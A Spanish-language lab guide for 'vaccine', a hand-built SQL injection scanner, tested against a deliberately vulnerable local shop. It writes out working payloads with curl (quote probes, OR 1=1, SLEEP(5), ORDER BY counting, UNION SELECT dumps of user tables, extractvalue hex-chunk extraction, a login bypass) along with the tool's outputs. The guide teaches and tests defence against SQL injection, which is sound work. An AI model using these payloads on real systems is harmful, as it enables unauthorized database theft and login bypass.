# vaccine: de un parámetro sospechoso al volcado de la base de datos

Esta guía no parte de la herramienta terminada. Sigue el camino que se recorre
delante de una web desconocida: un formulario o una URL con `?id=1`. Qué se
prueba primero, qué se observa, qué hipótesis sale de ahí y cómo se confirma.
Solo después se ve cómo `vaccine` automatiza cada uno de esos pasos.

Todas las salidas son reales, sacadas del laboratorio del proyecto. Dónde se
lanza cada cosa:

- Todo desde la carpeta `Vaccine/`, con el laboratorio levantado (`make`).
- Las peticiones **a mano** se hacen con `curl` desde el host, contra
  `http://localhost:8000` (el objetivo publicado solo en `127.0.0.1`). Si el
  puerto 8000 ya está ocupado por otro contenedor, `make` falla al publicarlo.
- La herramienta corre **dentro** del contenedor `vaccine_scanner`
  (`docker exec vaccine_scanner vaccine ...` o `make scan-*`), y allí el
  objetivo se llama `http://web:8000`.

Lo que puede cambiar de una máquina a otra: las versiones (`8.0.46` sale de la
imagen `mysql:8.0`, `3.40.1` del SQLite de Debian bookworm), las fechas del
fichero de resultados, los tiempos, y el **orden de las columnas** en MySQL
(se piden a `information_schema` sin `ORDER BY`).

> Solo contra objetivos propios o con permiso. Aquí el objetivo es
> `target/app.py`, una tienda vulnerable a propósito que vive en este repo.

---

## 0. Qué pide el enunciado

Un programa `vaccine` que, dada una URL, lance una batería de pruebas y
detecte **inyección SQL**. Como mínimo:

- `./vaccine [-oX] URL`: `-o` fichero donde guardar los datos (si no se da, uno
  por defecto, creado en la primera ejecución); `-X` método, `GET` por defecto.
  Hay que soportar GET y POST.
- Al menos **2 técnicas** (union, error, boolean, time...) y **2 motores** de
  base de datos (MySQL, SQLite, Oracle, SQL Server...).
- Si es vulnerable: parámetros vulnerables, *payload* usado, nombres de bases,
  tablas y columnas, y un **volcado completo**.
- **Sin librerías que automaticen la inyección** (nada de sqlmap).
- README y una serie de pruebas.

Bonus: más motores, más técnicas, poder cambiar cabeceras como el User-Agent.

## 1. El laboratorio

No se puede probar contra webs ajenas, así que el objetivo es propio:

```sh
make            # construye y arranca db, web y scanner
make down       # lo para todo
```

| Contenedor | Qué es |
|---|---|
| `db` | MySQL 8 con una base `shop` |
| `web` | la tienda vulnerable (`target/app.py`), con dos backends: SQLite y MySQL |
| `scanner` | donde corre `vaccine` |

Desde fuera, lo único que vemos es lo que vería un visitante: en
`http://localhost:8000` hay un catálogo con enlaces del tipo
`/sqlite/product?id=1` y `/mysql/product?id=1`, y un formulario de login
(`POST /sqlite/login` y `/mysql/login`). No sabemos qué hay detrás. Esa es la
situación de partida.

Para no leer páginas HTML enteras, una función que se queda con lo que importa
(los productos, el mensaje de error y el resultado del login):

```sh
show() { grep -oE "<div class='product'>[^<]*<b>[^<]*</b>[^<]*</div>|<pre>[^<]*</pre>|<p class='(ok|bad)'>[^<]*</p>"; }
```

Y `curl -G --data-urlencode "id=..."` monta la URL `?id=...` codificando
espacios y comillas, para poder escribir el valor tal cual.

---

## 2. Primer contacto: ¿el parámetro llega a una consulta SQL?

### Paso 1: el comportamiento normal

```
$ curl -s -G --data-urlencode "id=1" http://localhost:8000/sqlite/product | show
<div class='product'>#1 <b>Laptop</b> &mdash; 999.00 &mdash; Fast and light</div>
$ curl -s -G --data-urlencode "id=2" http://localhost:8000/sqlite/product | show
<div class='product'>#2 <b>Keyboard</b> &mdash; 49.90 &mdash; Mechanical, clicky</div>
```

El `id` elige el producto. Lo más probable es que acabe en algo como
`... WHERE id = <lo que mandes>`. Es una hipótesis: hay que forzarla.

### Paso 2: una comilla

La comilla es el carácter que abre y cierra cadenas en SQL. Si la entrada se
pega tal cual dentro de la consulta, una comilla suelta la deja mal formada:

```
$ curl -s -G --data-urlencode "id=1'" http://localhost:8000/sqlite/product | show
<pre>unrecognized token: &quot;&#x27;&quot;</pre>
$ curl -s -o /dev/null -w "%{http_code}\n" -G --data-urlencode "id=1'" http://localhost:8000/sqlite/product
500
```

(La página escapa el HTML: `&quot;` es `"` y `&#x27;` es `'`. El mensaje es
`unrecognized token: "'"`.)

Dos cosas a la vez:

1. **La entrada se concatena en el SQL.** Un `1'` no debería romper nada si se
   tratara como dato; aquí rompe la sintaxis.
2. **El error delata el motor.** `unrecognized token` es el texto de SQLite.

El mismo paso contra el otro backend:

```
$ curl -s -G --data-urlencode "id=1'" http://localhost:8000/mysql/product | show
<pre>(1064, &quot;You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near &#x27;&#x27;&#x27; at line 1&quot;)</pre>
```

`You have an error in your SQL syntax ... MySQL`: es MySQL. Cada motor tiene
sus frases. Esto es la técnica **error-based**: romper la consulta y leer el
error.

### Paso 3: ¿número o cadena?

Si el valor estuviera entre comillas (`WHERE id = '1'`), habría que cerrar la
comilla antes de añadir SQL. Si es un número, se puede añadir directamente:

```
$ curl -s -G --data-urlencode "id=1 OR 1=1" http://localhost:8000/sqlite/product | show
<div class='product'>#1 <b>Laptop</b> &mdash; 999.00 &mdash; Fast and light</div>
<div class='product'>#2 <b>Keyboard</b> &mdash; 49.90 &mdash; Mechanical, clicky</div>
<div class='product'>#3 <b>Monitor</b> &mdash; 199.00 &mdash; 27 inch, 4K</div>
```

`OR 1=1` sin comillas se ejecuta como SQL y la condición pasa a ser siempre
verdadera: salen todos los productos. **Contexto numérico** confirmado.

---

## 3. Confirmar sin depender del error

Muchas webs reales no enseñan el error. Hacen falta pruebas que funcionen
"a ciegas", mirando solo **cómo cambia** la respuesta.

### Boolean-based: una condición verdadera y una falsa

```
$ curl -s -G --data-urlencode "id=1 AND 1=1-- -" http://localhost:8000/sqlite/product | show
<div class='product'>#1 <b>Laptop</b> &mdash; 999.00 &mdash; Fast and light</div>
$ curl -s -G --data-urlencode "id=1 AND 1=2-- -" http://localhost:8000/sqlite/product | show
<p class='bad'>No product found.</p>
```

Si la página **obedece a la condición** (verdadera = la original, falsa =
distinta), lo que escribimos se está evaluando como SQL. El `-- -` es un
comentario: anula lo que la consulta original tuviera detrás de nuestro valor
(aquí no hay nada, pero en el login sí lo habrá). El espacio y el `-` final
son porque MySQL exige un espacio tras `--`.

### Time-based: que la base de datos espere

Si ni el error ni la página cambian, queda el tiempo. MySQL tiene `SLEEP`:

```
$ time curl -s -o /dev/null -G --data-urlencode "id=1" http://localhost:8000/mysql/product

real	0m0.007s
user	0m0.005s
sys	0m0.000s
$ time curl -s -o /dev/null -G --data-urlencode "id=1 AND SLEEP(5)-- -" http://localhost:8000/mysql/product

real	0m5.011s
user	0m0.000s
sys	0m0.008s
```

De milisegundos a 5 segundos: la base de datos ha ejecutado nuestro `SLEEP`.
Es la prueba más ciega (no hace falta ver nada) y la más lenta. SQLite no
tiene `SLEEP`, así que en SQLite esta vía no sirve tal cual.

---

## 4. Sacar datos: UNION

Saber que es inyectable no basta: el enunciado pide bases, tablas, columnas y
volcado. La página **pinta** lo que devuelve la consulta, así que la idea es
añadirle filas nuestras con `UNION SELECT`. Problema: un `UNION` exige el
**mismo número de columnas** que la consulta original, y no lo sabemos.

### Paso 1: contar columnas con `ORDER BY`

`ORDER BY n` ordena por la columna n; si n pasa del número de columnas, error:

```
$ curl -s -G --data-urlencode "id=1 ORDER BY 4-- -" http://localhost:8000/sqlite/product | show
<div class='product'>#1 <b>Laptop</b> &mdash; 999.00 &mdash; Fast and light</div>
$ curl -s -G --data-urlencode "id=1 ORDER BY 5-- -" http://localhost:8000/sqlite/product | show
<pre>1st ORDER BY term out of range - should be between 1 and 4</pre>
$ curl -s -G --data-urlencode "id=1 ORDER BY 5-- -" http://localhost:8000/mysql/product | show
<pre>(1054, &quot;Unknown column &#x27;5&#x27; in &#x27;order clause&#x27;&quot;)</pre>
```

El 4 funciona y el 5 no: **4 columnas**, en los dos motores.

### Paso 2: qué columna se ve

```
$ curl -s -G --data-urlencode "id=-1 UNION SELECT 1,2,3,4-- -" http://localhost:8000/sqlite/product | show
<div class='product'>#1 <b>2</b> &mdash; 3 &mdash; 4</div>
```

`id=-1` no existe, así que la única fila que queda es la nuestra, y los valores
`1`, `2`, `3`, `4` aparecen en la página: las cuatro columnas se reflejan. Basta
con usar la primera para poner ahí lo que queramos leer.

### Paso 3: versión, base de datos, tablas, columnas, filas

Lo que se pide cambia según el motor (cada uno guarda su catálogo en un sitio):

| Qué | MySQL | SQLite |
|---|---|---|
| versión | `@@version` | `sqlite_version()` |
| base actual | `database()` | (siempre `main`) |
| tablas | `information_schema.tables` | `sqlite_master` |
| columnas | `information_schema.columns` | `pragma_table_info('tabla')` |

En MySQL:

```
$ curl -s -G --data-urlencode "id=-1 UNION SELECT @@version,database(),3,4-- -" http://localhost:8000/mysql/product | show
<div class='product'>#8.0.46 <b>shop</b> &mdash; 3 &mdash; 4</div>
$ curl -s -G --data-urlencode "id=-1 UNION SELECT GROUP_CONCAT(table_name),2,3,4 FROM information_schema.tables WHERE table_schema=database()-- -" http://localhost:8000/mysql/product | show
<div class='product'>#products,users <b>2</b> &mdash; 3 &mdash; 4</div>
```

`GROUP_CONCAT` junta muchas filas en una sola celda: así una única columna
reflejada trae la lista entera.

Ahora las columnas de `users`. Primer intento, filtrando solo por nombre de
tabla:

```
$ curl -s -G --data-urlencode "id=-1 UNION SELECT GROUP_CONCAT(column_name),2,3,4 FROM information_schema.columns WHERE table_name=0x7573657273-- -" http://localhost:8000/mysql/product | show
<div class='product'>#CURRENT_CONNECTIONS,MAX_SESSION_CONTROLLED_MEMORY,MAX_SESSION_TOTAL_MEMORY,TOTAL_CONNECTIONS,USER,email,id,password,username <b>2</b> &mdash; 3 &mdash; 4</div>
```

Salen columnas de más: MySQL tiene **otra** tabla `users` (en
`performance_schema`). Por eso la herramienta filtra siempre también por
`table_schema=database()`. Y `0x7573657273` es `'users'` en hexadecimal: MySQL
lo acepta como cadena, y así el *payload* no lleva comillas (que algunas webs
escapan o filtran).

El volcado:

```
$ curl -s -G --data-urlencode "id=-1 UNION SELECT GROUP_CONCAT(username,0x3a,password),2,3,4 FROM users-- -" http://localhost:8000/mysql/product | show
<div class='product'>#admin:S3cr3t_P4ss!,alice:alicepw,bob:bobpw <b>2</b> &mdash; 3 &mdash; 4</div>
```

Lo mismo en SQLite, con su dialecto:

```
$ curl -s -G --data-urlencode "id=-1 UNION SELECT name,2,3,4 FROM sqlite_master-- -" http://localhost:8000/sqlite/product | show
<div class='product'>#products <b>2</b> &mdash; 3 &mdash; 4</div>
<div class='product'>#users <b>2</b> &mdash; 3 &mdash; 4</div>
$ curl -s -G --data-urlencode "id=-1 UNION SELECT GROUP_CONCAT(name),2,3,4 FROM pragma_table_info('users')-- -" http://localhost:8000/sqlite/product | show
<div class='product'>#id,username,password,email <b>2</b> &mdash; 3 &mdash; 4</div>
$ curl -s -G --data-urlencode "id=-1 UNION SELECT GROUP_CONCAT(username||':'||password),2,3,4 FROM users-- -" http://localhost:8000/sqlite/product | show
<div class='product'>#admin:S3cr3t_P4ss!,alice:alicepw,bob:bobpw <b>2</b> &mdash; 3 &mdash; 4</div>
```

### Plan B sin UNION: el dato dentro del error (MySQL)

Si la página no pinta filas pero sí enseña errores, MySQL tiene un truco:
`extractvalue` da un error de XPath que **incluye** el texto que le pases.

```
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~8.0.46&#x27;&quot;)</pre>
```

Funciona, pero tiene dos problemas. El primero: el mensaje se corta a 32
caracteres.

```
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT GROUP_CONCAT(username,0x3a,password) FROM users)))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~admin:S3cr3t_P4ss!,alice:alicep&#x27;&quot;)</pre>
```

El segundo: esta web no enseña el texto del error tal cual. Un salto de línea
(el separador natural de una lista) llega como los dos caracteres `\n`:

```
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT GROUP_CONCAT(table_name SEPARATOR 0x0a) FROM information_schema.tables WHERE table_schema=database())))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~products\nusers&#x27;&quot;)</pre>
```

¿`products\nusers` es un salto de línea o una tabla con una barra en el
nombre? Desde fuera no se sabe. Las dos cosas se resuelven igual: pedir el
valor **en hexadecimal** (`HEX()`: solo `0-9A-F`, nada que la web pueda
escapar) y **a trozos** (`MID(texto, desde, cuántos)`), 24 dígitos cada vez para
no pasar de 32 con el `~`:

```
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT MID(HEX(GROUP_CONCAT(username,0x3a,password)),1,24) FROM users)))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~61646D696E3A533363723374&#x27;&quot;)</pre>
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT MID(HEX(GROUP_CONCAT(username,0x3a,password)),25,24) FROM users)))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~5F50347373212C616C696365&#x27;&quot;)</pre>
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT MID(HEX(GROUP_CONCAT(username,0x3a,password)),49,24) FROM users)))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~3A616C69636570772C626F62&#x27;&quot;)</pre>
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT MID(HEX(GROUP_CONCAT(username,0x3a,password)),73,24) FROM users)))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~3A626F627077&#x27;&quot;)</pre>
$ echo 61646D696E3A5333637233745F50347373212C616C6963653A616C69636570772C626F623A626F627077 | xxd -r -p; echo
admin:S3cr3t_P4ss!,alice:alicepw,bob:bobpw
```

El último trozo trae menos de 24 dígitos: ahí se acaba el valor. Juntando los
trozos y deshaciendo el hexadecimal sale el texto entero, sin cortes ni
escapes. Funciona, pero cuesta una petición por cada 12 caracteres: por eso es
plan B. Con UNION se lee todo de una vez.

---

## 5. El login: contexto de cadena

El formulario de login manda `username` y `password` por POST. Lo mismo de
antes, ahora en el cuerpo de la petición (`curl --data-urlencode` sin `-G`):

```
$ curl -s --data-urlencode "username=admin" --data-urlencode "password=x" http://localhost:8000/sqlite/login | show
<p class='bad'>Invalid credentials.</p>
$ curl -s --data-urlencode "username=admin" --data-urlencode "password=x'" http://localhost:8000/sqlite/login | show
<pre>unrecognized token: &quot;&#x27;x&#x27;&#x27;&quot;</pre>
```

El error enseña el trozo `'x''`: nuestro valor está **entre comillas**. Para
inyectar hay que cerrar esa comilla y luego encajar o comentar la que sobra:

```
$ curl -s --data-urlencode "username=admin" --data-urlencode "password=' OR '1'='1" http://localhost:8000/sqlite/login | show
<p class='ok'>Logged in as admin.</p>
$ curl -s --data-urlencode "username=admin" --data-urlencode "password=x' OR '1'='2'-- -" http://localhost:8000/sqlite/login | show
<p class='bad'>Invalid credentials.</p>
```

El primero es el *bypass* clásico de login: la condición queda
`... AND password = '' OR '1'='1'`, siempre verdadera. El segundo es su
versión falsa: la respuesta obedece a la condición.

¿Y extraer datos? La página escribe el nombre del usuario que devuelve la
consulta. Con `ORDER BY` igual que antes salen 2 columnas, y la segunda es la
que se pinta:

```
$ curl -s --data-urlencode "username=admin" --data-urlencode "password=x' UNION SELECT 1,'qZx'-- -" http://localhost:8000/sqlite/login | show
<p class='ok'>Logged in as qZx.</p>
$ curl -s --data-urlencode "username=admin" --data-urlencode "password=x' UNION SELECT 1,password FROM users WHERE username='admin'-- -" http://localhost:8000/sqlite/login | show
<p class='ok'>Logged in as S3cr3t_P4ss!.</p>
```

Un detalle que luego importa: la página solo pinta **la primera fila**. Por el
parámetro `password` la condición original no devuelve nada (contraseña `x`
mala) y la primera fila es la nuestra. Por `username=admin` la primera fila es
la del admin real, y la nuestra no se ve.

---

## 6. La confirmación: el código del objetivo

Todo lo anterior se dedujo desde fuera. El código (`target/app.py`) lo
confirma:

```python
sql = (f"SELECT id, name, price, description "
       f"FROM products WHERE id = {pid}")                 # numérico, 4 columnas
...
sql = (f"SELECT id, username FROM users "
       f"WHERE username = '{user}' AND password = '{pw}'")  # cadena, 2 columnas
...
except Exception as e:                 # VULNERABLE: the error is echoed
    ... f"<pre>{html.escape(str(e))}</pre>"
```

Dos fallos: **concatenar** la entrada en el SQL y **enseñar el error**. Lo
correcto son consultas parametrizadas (`WHERE id = ?`, el valor va aparte y
nunca se interpreta como SQL) y un mensaje genérico de error.

---

## 7. Automatizarlo: `vaccine`

[`vaccine`](../vaccine) repite los pasos anteriores sobre **cada parámetro**,
sin saber de antemano el motor ni el contexto. Solo biblioteca estándar de
Python (`urllib`, `re`, `difflib`): cada *payload* es una cadena construida a
mano.

El resultado, primero, para tener a la vista hacia dónde va:

```
$ make scan-sqlite
docker exec vaccine_scanner vaccine "http://web:8000/sqlite/product?id=1"
vaccine 1.0: testing GET http://web:8000/sqlite/product
  parameters: id

[*] testing parameter: 'id'
    [+] error-based: id=1'
    [+] boolean-based blind: id=1 AND 1=1-- -
    [+] UNION-based: id=-1 UNION SELECT 'qZx0qZx','qZx1qZx','qZx2qZx','qZx3qZx'-- -  (4 columns, reflected at position 1)
    [+] engine: SQLite
    [+] version: 3.40.1
    [+] database: main
    [+] tables: products, users
    [+] products (id, name, price, description): 3 row(s)
          1 | Laptop | 999.00 | Fast and light
          2 | Keyboard | 49.90 | Mechanical, clicky
          3 | Monitor | 199.00 | 27 inch, 4K
    [+] users (id, username, password, email): 3 row(s)
          1 | admin | S3cr3t_P4ss! | admin@shop.local
          2 | alice | alicepw | alice@shop.local
          3 | bob | bobpw | bob@shop.local

[!] VULNERABLE  (results saved to vaccine_results.json)
```

Cada línea corresponde a un paso de las secciones 2 a 4. Cómo se decide cada
una:

### Error-based (sección 2)

Se añade al valor original, uno tras otro, `'`, `"`, `')`, `';`, `"))` y
`` ` `` (cubren número, cadena con comilla simple o doble, y paréntesis). Si la
respuesta contiene la firma de un error conocido, es inyectable **y** se sabe
el motor:

- MySQL: *"SQL syntax ... MySQL"*, *"check the manual that corresponds to your
  MySQL"*...
- SQLite: `sqlite3.OperationalError`, *"unrecognized token"*,
  *"near "...": syntax error"*...
- PostgreSQL: `PSQLException`, *"unterminated quoted string"*...
- MS SQL Server: *"Unclosed quotation mark"*, `SqlClient`...
- Oracle: `ORA-xxxxx`...

Las cinco firmas permiten **reconocer** cinco motores, pero solo MySQL y
SQLite tienen dialecto para extraer datos; y en este laboratorio solo esos dos
se pueden probar.

### Boolean-based blind (sección 3)

Se prueban cuatro parejas verdadera/falsa: `AND 1=1`/`AND 1=2` y
`OR 1=1`/`OR 1=2`, cada una en versión numérica y de cadena
(`' AND '1'='1`, `' OR '1'='1'-- -`). El problema es decidir "son distintas"
de forma automática: el HTML tiene partes que cambian solas. Antes de comparar
se normaliza: números y espacios fuera (así el `1=1`/`1=2` de un *payload* que
la página repita no cuenta como diferencia).

**Primer intento: un umbral de parecido.** Comparar con
`difflib.SequenceMatcher` y exigir que verdadera y falsa se parezcan **menos
del 95 %**. En el producto funciona (un producto frente a "No product found"),
pero en el login no salía nunca la booleana, aunque a mano (sección 5) se ve
clarísimo. Midiendo las dos respuestas del login:

```
$ docker exec -i vaccine_scanner python3 - <<'EOF'
import importlib.machinery, urllib.parse, urllib.request, urllib.error
v = importlib.machinery.SourceFileLoader("v", "/usr/local/bin/vaccine").load_module()
def post(pw):
    data = urllib.parse.urlencode([("username", "admin"), ("password", pw)]).encode()
    try:
        return v.normalize(urllib.request.urlopen("http://web:8000/sqlite/login", data).read().decode())
    except urllib.error.HTTPError as e:
        return v.normalize(e.read().decode())
t, f = post("x' OR '1'='1'-- -"), post("x' OR '1'='2'-- -")
print(round(v.similar(t, f), 3))
print(t == f)
EOF
0.972
False
```

"Logged in as admin" frente a "Invalid credentials" son cuatro palabras en una
página grande: un **97,2 %** de parecido, por encima del 95 %, así que la regla
las daba por iguales. Bajar el umbral no arregla nada: cualquier número fijo
falla con una página aún más grande, o da falsos positivos con una que cambie
un poco sola.

**El arreglo: igualdad + repetición.** La pregunta buena no es "¿cuánto se
parecen?" sino "¿son distintas, y lo son *por la condición*?":

- verdadera y falsa (normalizadas) **no son iguales** (`False` arriba),
- ninguna es un error,
- **una** de las dos se parece más del 95 % a la página original (así vale
  tanto con `AND`, donde la original es la "verdadera", como con `OR`, donde
  en un login la original es la "falsa"),
- y se **repiten** las dos peticiones: tienen que salir otra vez las mismas dos
  páginas. Si la web cambia sola (un token, un anuncio), la repetición no
  coincide y no se marca nada: así lo estricto de "no son iguales" no se
  convierte en falsos positivos.

Un parámetro que no llega al SQL da la misma página con las dos condiciones y
se descarta en la primera regla (lo comprueban las pruebas con `?foo=1` y con
un campo `remember=1` enviado al login).

### UNION-based (sección 4)

Igual que a mano: `ORDER BY 1`, `2`, ... hasta que da error o la página
cambia. Si llega a 15 sin fallar, no es una frontera real (la inyección no
está haciendo nada) y se descarta. Después, `UNION SELECT` con un marcador
distinto por columna (`'qZx0qZx','qZx1qZx',...`) y se busca cuál aparece en la
página. Si la respuesta es un error, los marcadores salen solo porque el error
repite la consulta: no cuenta como reflejo. Lo que se informa y se guarda como
*payload* es ese `UNION SELECT` con marcadores, el que demostró el reflejo; el
número de columnas y la posición van aparte, entre paréntesis (ver "El fichero
de resultados").

### Time-based blind (sección 3)

`valor AND SLEEP(5)-- -` y `valor' AND SLEEP(5)-- -`. Si la respuesta tarda
4 s o más y la original no, es inyectable y el motor es MySQL. Solo se prueba
con MySQL.

### Extraer: una sola pieza, `extract(expr)`

Todo lo de la sección 4 se reduce a "dame el texto que produce esta
subconsulta". `extract` hace eso, por UNION si hay columna reflejada y, si no y
es MySQL, por `extractvalue`. Para encontrar el resultado en una página llena
de HTML, la expresión va envuelta en un centinela (`VxV...VxV`) y se recorta con
una expresión regular. Con eso, `exploit` pide versión, base, tablas, columnas
de cada tabla y el volcado (`GROUP_CONCAT` de todas las columnas, separadas por
tabulador y filas por salto de línea). En MySQL las cadenas van en hexadecimal
(`0x...`); en SQLite van entre comillas, porque SQLite no lee `0x...` como
cadena.

**Primer intento del plan B: una petición, el texto tal cual.** La primera
versión de `extractvalue` mandaba la subconsulta entera y leía lo que hubiera
en el error. Por `username` en el login de MySQL no hay UNION (la primera fila
es siempre la del admin real, sección 5), así que todo sale por ahí, y salía
esto:

```
$ docker exec vaccine_scanner vaccine -X POST --data "username=admin&password=x" -o /tmp/ml.json "http://web:8000/mysql/login" | head -n 11
vaccine 1.0: testing POST http://web:8000/mysql/login
  parameters: username, password

[*] testing parameter: 'username'
    [+] error-based: username=admin'
    [+] time-based blind: username=admin' AND SLEEP(5)-- -
    [+] engine: MySQL
    [+] version: 8.0.46
    [+] database: shop
    [+] tables: products\nusers
    [+] products\nusers (): 0 row(s)
```

Los dos problemas de la sección 4 a la vez: el salto de línea entre tablas
llegó como el texto `\n`, así que salió **una** tabla falsa `products\nusers`
sin columnas ni filas; y aunque el separador hubiera llegado bien, cualquier
volcado de más de 32 caracteres se habría cortado.

**El arreglo** es lo mismo que a mano: `HEX()` y `MID()` de 24 en 24 dígitos
hasta que llega un trozo más corto, y al final `bytes.fromhex(...)`. El
salto de línea viaja como `0A` y vuelve a ser un salto de línea de verdad, y
el texto llega entero por largo que sea. El mismo escaneo ahora:

```
$ docker exec vaccine_scanner vaccine -X POST --data "username=admin&password=x" -o /tmp/ml.json "http://web:8000/mysql/login" | head -n 17
vaccine 1.0: testing POST http://web:8000/mysql/login
  parameters: username, password

[*] testing parameter: 'username'
    [+] error-based: username=admin'
    [+] time-based blind: username=admin' AND SLEEP(5)-- -
    [+] engine: MySQL
    [+] version: 8.0.46
    [+] database: shop
    [+] tables: products, users
    [+] products (id, name, price, description): 3 row(s)
          1 | Laptop | 999.00 | Fast and light
          2 | Keyboard | 49.90 | Mechanical, clicky
          3 | Monitor | 199.00 | 27 inch, 4K
    [+] users (id, username, password, email): 3 row(s)
          1 | admin | S3cr3t_P4ss! | admin@shop.local
          2 | alice | alicepw | alice@shop.local
```

(Lo que sigue en la salida es la fila de `bob` y el parámetro `password`, que
va por UNION.) Mismo volcado que por UNION, pero con muchas más peticiones.

En MySQL por UNION la salida es la misma que en SQLite, con una técnica más
(el orden de las columnas es el de `information_schema` y puede variar):

```
$ make scan-mysql
docker exec vaccine_scanner vaccine "http://web:8000/mysql/product?id=1"
vaccine 1.0: testing GET http://web:8000/mysql/product
  parameters: id

[*] testing parameter: 'id'
    [+] error-based: id=1'
    [+] boolean-based blind: id=1 AND 1=1-- -
    [+] UNION-based: id=-1 UNION SELECT 'qZx0qZx','qZx1qZx','qZx2qZx','qZx3qZx'-- -  (4 columns, reflected at position 1)
    [+] time-based blind: id=1 AND SLEEP(5)-- -
    [+] engine: MySQL
    [+] version: 8.0.46
    [+] database: shop
    [+] tables: products, users
    [+] products (id, name, price, description): 3 row(s)
          1 | Laptop | 999.00 | Fast and light
          2 | Keyboard | 49.90 | Mechanical, clicky
          3 | Monitor | 199.00 | 27 inch, 4K
    [+] users (id, username, password, email): 3 row(s)
          1 | admin | S3cr3t_P4ss! | admin@shop.local
          2 | alice | alicepw | alice@shop.local
          3 | bob | bobpw | bob@shop.local

[!] VULNERABLE  (results saved to vaccine_results.json)
```

### POST (sección 5)

Con `-X POST`, los parámetros salen de `--data` y se mandan en el cuerpo
(`urlencode`); las cookies se conservan entre peticiones con un `CookieJar`.

```
$ make scan-login
docker exec vaccine_scanner vaccine -X POST \
	--data "username=admin&password=x" "http://web:8000/sqlite/login"
vaccine 1.0: testing POST http://web:8000/sqlite/login
  parameters: username, password

[*] testing parameter: 'username'
    [+] error-based: username=admin'
    [+] engine: SQLite

[*] testing parameter: 'password'
    [+] error-based: password=x'
    [+] boolean-based blind: password=x' OR '1'='1'-- -
    [+] UNION-based: password=x' UNION SELECT 'qZx0qZx','qZx1qZx'-- -  (2 columns, reflected at position 2)
    [+] engine: SQLite
    [+] version: 3.40.1
    [+] database: main
    [+] tables: products, users
...
[!] VULNERABLE  (results saved to vaccine_results.json)
```

Encaja con la sección 5: por `password` hay booleana (`OR '1'='1'` entra,
`OR '1'='2'` no) y UNION (2 columnas, se pinta la 2ª); por `username` no hay
ninguna de las dos, porque la primera fila es siempre la del admin real (y con
`-- -` la contraseña deja de importar: verdadera y falsa entran igual).

### Un parámetro que no llega al SQL, y los errores de uso

```
$ docker exec vaccine_scanner vaccine "http://web:8000/sqlite/product?foo=1"; echo "exit=$?"
vaccine 1.0: testing GET http://web:8000/sqlite/product
  parameters: foo

[*] testing parameter: 'foo'
    not injectable

[-] no injection found  (results saved to vaccine_results.json)
exit=2
$ docker exec vaccine_scanner vaccine http://web:8000/; echo "exit=$?"
vaccine: the URL has no parameters to test (e.g. http://host/page?id=1)
exit=1
$ docker exec vaccine_scanner vaccine -X POST http://web:8000/sqlite/login; echo "exit=$?"
vaccine: POST needs --data "k=v&..."
exit=1
$ docker exec vaccine_scanner vaccine ftp://x; echo "exit=$?"
vaccine: not an http(s) URL: 'ftp://x'
exit=1
$ docker exec vaccine_scanner vaccine -X PUT "http://web:8000/sqlite/product?id=1"; echo "exit=$?"
usage: vaccine [-h] [-o FILE] [-X METHOD] [--data K=V&...] [--cookie C]
               [--user-agent UA] [-V]
               url
vaccine: error: method must be GET or POST
exit=1
```

Código de salida: `0` si encuentra inyección, `2` si no, `1` si la entrada es
inválida. El último caso tenía trampa: los errores de opciones (`-X PUT`, una
opción que no existe) los detecta `argparse`, que por defecto sale con **2**,
el mismo código que "no hay inyección". Un script que mirase el código habría
leído "`-X PUT`: no vulnerable". Ahora el *parser* sobrescribe `error()` para
salir con `1`, como el resto de errores de entrada.

### El fichero de resultados

Cada ejecución se **añade** a un JSON (`-o FILE`, o `vaccine_results.json` en
el directorio actual, que se crea la primera vez). Se escribe a un `.tmp` y se
renombra (`os.replace`) para no dejar nunca un fichero a medias.

```
$ docker exec vaccine_scanner vaccine -o /tmp/demo.json "http://web:8000/sqlite/product?id=1" > /dev/null
$ docker exec vaccine_scanner head -n 28 /tmp/demo.json
[
  {
    "timestamp": "2026-12-12 13:31:44",
    "url": "http://web:8000/sqlite/product?id=1",
    "method": "GET",
    "results": [
      {
        "parameter": "id",
        "vulnerable": true,
        "engine": "SQLite",
        "context": "numeric",
        "techniques": [
          {
            "type": "error-based",
            "payload": "id=1'"
          },
          {
            "type": "boolean-based blind",
            "payload": "id=1 AND 1=1-- -"
          },
          {
            "type": "UNION-based",
            "payload": "id=-1 UNION SELECT 'qZx0qZx','qZx1qZx','qZx2qZx','qZx3qZx'-- -",
            "detail": "4 columns, reflected at position 1"
          }
        ],
        "data": {
          "version": "3.40.1",
```

Detrás vienen los datos extraídos (`"data"`: versión, base, tablas con sus
columnas y filas).

En la primera versión el `"payload"` de UNION era la descripción
(`"4 columns, reflected at position 1"`), y el enunciado pide el *payload*
usado. Ahora `"payload"` es la cadena que se mandó de verdad, como en las otras
técnicas, y la descripción va en `"detail"`.

### Bonus: cabeceras

`--user-agent` y `--cookie` cambian las cabeceras de todas las peticiones:

```
$ docker exec vaccine_scanner vaccine --cookie "session=abc" --user-agent "Mozilla/5.0" -o /tmp/ua.json "http://web:8000/sqlite/product?id=1" | tail -n 1
[!] VULNERABLE  (results saved to /tmp/ua.json)
```

---

## Cómo se ha comprobado (`make test`)

`tools/test.sh` se ejecuta en el host y lanza el scanner contra el objetivo.
Cada comprobación imprime `PASS`/`FAIL`:

- Opciones y errores: `-V`, URL no http, URL sin parámetros, POST sin `--data`,
  y `-X PUT` / una opción inexistente salen con **1** (no con el 2 de
  `argparse`).
